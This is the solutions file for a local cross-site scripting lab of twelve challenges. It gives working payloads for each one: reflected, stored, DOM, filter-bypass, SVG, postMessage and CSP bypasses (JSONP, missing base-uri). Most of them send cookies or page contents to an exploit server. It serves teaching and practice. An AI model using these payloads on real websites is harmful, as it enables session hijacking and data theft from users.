# Solutions · Cross-site scripting (Staplebound)

Spoilers. Flags are random for every new container, so this file shows where each one lives and
how to reach it. `tests/solve.py` does the same over HTTP.

Site: `http://127.0.0.1:8120` · Exploit server: `http://localhost:8121` (written `EXP` below)

Most challenges end the same way. The script sends the victim's cookie to the exploit server:

```js
fetch('http://localhost:8121/x?c='+encodeURIComponent(document.cookie))
```

The log shows `sb_session=...`. Put that cookie in your browser for `127.0.0.1`, open `/account`
and read the collection code. `STEAL` below stands for that line of JavaScript.

| # | Challenge | Where | Technique | Victim |
|---|-----------|-------|-----------|--------|
| 1 | Search | `/search?q=` | Reflected, HTML | Ines (report) |
| 2 | Letters | `/zine/1` | Stored | Oona (reads letters) |
| 3 | Shelf filter | `/shelf?tag=` | Reflected, attribute | Teo (report) |
| 4 | Fair badge | `/badge?name=` | Reflected, JavaScript string | Mika (report) |
| 5 | Swap meets | `/meets#city=` | DOM, `innerHTML` | Juno (report) |
| 6 | Website link | profile | `javascript:` URL | Bram (clicks the link) |
| 7 | Zine description | new zine | Filter bypass | Edith (front page) |
| 8 | The board | `/board` | CSP `script-src 'self'` + JSONP | Agnes (reads notices) |
| 9 | Zine cover | upload | SVG | Pax (report) |
| 10 | Support inbox | `/support` | Blind, HttpOnly | Dot (back room) |
| 11 | Shelf widget | `/widget` | postMessage | Otis (exploit server) |
| 12 | The console | member card | Strict CSP without `base-uri` | the admin |

Reports go through the footer link **Report this page**: the volunteer for that part of the site
opens the address you paste.

---

## 1 · Search

The term is printed as typed.

```
http://127.0.0.1:8120/search?q=<script>STEAL</script>
```

URL-encode it and report it.

## 2 · Letters to the maker

Sign up, open *Low Tide #4* and post a letter:

```html
Lovely issue. <script>STEAL</script>
```

Oona opens the page as soon as the letter arrives.

## 3 · Shelf filter

The tag is printed inside `value="..."`. `<` and `>` are encoded, the double quote is not:

```
/shelf?tag=" autofocus onfocus="STEAL
```

## 4 · Fair badge maker

The name lands in `var badgeName = '...'`. `'` becomes `\'`, `<` and `>` are encoded, the backslash
is left alone. Send a backslash yourself: `\'` becomes `\\'`, an escaped backslash followed by a
quote that closes the string. No single quotes in your own code:

```
/badge?name=\';fetch("http://localhost:8121/x?c="+encodeURIComponent(document.cookie))//
```

## 5 · Swap meets

`/assets/meets.js` reads `city` from the fragment and writes it with `innerHTML`:

```
/meets#city=<img src=x onerror="STEAL">
```

Report the whole address, fragment included.

## 6 · Website link

The profile form only checks that the link contains `http://` somewhere:

```
javascript:fetch('http://localhost:8121/x?c='+encodeURIComponent(document.cookie))//http://
```

Save it and press **Ask for the verified stamp**. Bram follows the link.

## 7 · Zine description

The filter removes `<script>` and replaces ` on...=` when a space comes before it. A slash
separates attributes just as well:

```html
<p>Eight pages about scissors.</p><svg/onload=STEAL>
```

List the zine, then **Ask for a place on the front page**.

## 8 · The board

`Content-Security-Policy: script-src 'self'`. Inline scripts are blocked, scripts from the site
are not, and `/api/zines?callback=` returns whatever callback you name as JavaScript:

```html
<script src="/api/zines?callback=fetch('http://localhost:8121/x?c='%2Bdocument.cookie)//"></script>
```

## 9 · Zine cover

Upload an SVG as the cover of a new zine:

```xml
<svg xmlns="http://www.w3.org/2000/svg"><script>STEAL</script></svg>
```

The zine page shows it with `<img src="/uploads/....svg">`. Report that address: opened on its
own, the SVG is a document of the site.

## 10 · Support inbox

The message is shown raw in `/backroom/inbox`. The staff cookie is HttpOnly, so there is nothing
to steal: read pages with the staff member's own session. First look around:

```html
<script>fetch('http://localhost:8121/x',{method:'POST',body:location+' '+document.body.innerHTML})</script>
```

The page that comes back has a menu with `/backroom/lockers`. Fetch it and send it out:

```html
<script>fetch('/backroom/lockers').then(r=>r.text()).then(t=>fetch('http://localhost:8121/x',{method:'POST',body:t}))</script>
```

## 11 · Shelf widget

`/assets/widget.js` accepts `{kind: 'shelf-title', title: ...}` from any window and writes the
title with `innerHTML`. Store this page on the exploit server and send Otis to it:

```html
<body style="margin:0"><h1 style="height:100vh;margin:0">Free zines. Click anywhere.</h1>
<script>
document.addEventListener('click', function () {
  var shelf = window.open('http://127.0.0.1:8120/widget');
  setTimeout(function () {
    shelf.postMessage({kind: 'shelf-title', title: '<img src=x onerror="STEAL">'}, '*');
  }, 1500);
});
</script></body>
```

A frame would not do: inside a frame on another site the widget loads without Otis's cookie.

## 12 · The console

The name on the member card is printed raw in `/members` and in `/console/requests`. Both carry
`script-src 'nonce-...'` and `default-src 'self'`, but no `base-uri`, and both load a script by a
relative address after the cards.

1. Store this on the exploit server as `/assets/console.js`, with `Content-Type: application/javascript`:

   ```js
   fetch('http://127.0.0.1:8120/console/settings').then(r => r.text()).then(t => {
     location = 'http://localhost:8121/x?c=' + encodeURIComponent(t.match(/FLAG\{[^}]+\}/)[0]);
   });
   ```
2. Set the name on your card to `<base href="http://localhost:8121/">`.
3. Press **Ask for maker status**. The console now loads `/assets/console.js` from your server,
   with the nonce. `fetch` to your server is blocked by the policy, so the script leaves by
   navigating.

To find `/console/settings` without knowing it, send yourself `document.body.innerText` first.
